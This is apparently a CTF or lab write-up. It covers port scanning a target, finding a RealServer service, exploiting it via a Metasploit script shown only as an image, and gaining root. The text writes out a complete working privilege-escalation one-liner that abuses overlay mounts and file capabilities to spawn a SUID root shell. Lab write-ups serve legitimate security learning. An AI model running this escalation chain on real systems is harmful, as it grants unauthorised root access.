The first thing that I did was run a netcat against the ip we were given to see what ports were open
<img width="526" height="69" alt="image" src="https://github.com/user-attachments/assets/d74c5a0b-5fa7-4f0f-9963-1df12f05d252" />

This allowed me to see what ports could potentially be exploited. 7070 seemed peculiar, so I ran and nmap on that with a regular cmd terminal
<img width="796" height="264" alt="image" src="https://github.com/user-attachments/assets/684bd83e-5414-4536-8f26-c7d5c3345649" />

This lead me to find something called "realserver"  so I did some digging on that and found this [exploitdb](https://www.exploit-db.com/exploits/49613) page.

Using metasploit and the exploit script, I made my own exploitation script that I think will work here: 

<img width="899" height="1120" alt="image" src="https://github.com/user-attachments/assets/95a58dd5-a8b9-44eb-88bd-a3456547741e" />

After running a whoami and a ls a ran a lsb_release to get the linux standard base release
<img width="556" height="385" alt="image" src="https://github.com/user-attachments/assets/c7e460b5-6fe4-4bed-8795-38bd35560d67" />

I ran this command: unshare -rm sh -c "mkdir l u w m && cp /u*/b*/p*3 l/;setcap cap_setuid+eip l/python3;

and then I rsn this command: mount -t overlay overlay -o rw,lowerdir=l,upperdir=u,workdir=w m && touch m/*;" && u/python3 -c 'import os;os.setuid(0);os.system("cp /bin/bash /var/tmp/bash && chmod 4755 /var/tmp/bash && /var/tmp/bash -p && rm -rf l m u w /var/tmp/bash")'

This gave me root access

Root and user flags:

<img width="412" height="46" alt="image" src="https://github.com/user-attachments/assets/6f8cbd03-f930-4287-8fb8-174ad79f9e95" />

<img width="314" height="56" alt="image" src="https://github.com/user-attachments/assets/c3e58f52-0bdd-4587-99b4-dddac6361ced" />

Password hashes:

<img width="568" height="104" alt="image" src="https://github.com/user-attachments/assets/26bbe557-8d26-4459-a536-ea1a61ff470e" />

<img width="369" height="68" alt="image" src="https://github.com/user-attachments/assets/a6eb1cbe-27dc-4646-a055-2920e43aa5f1" />





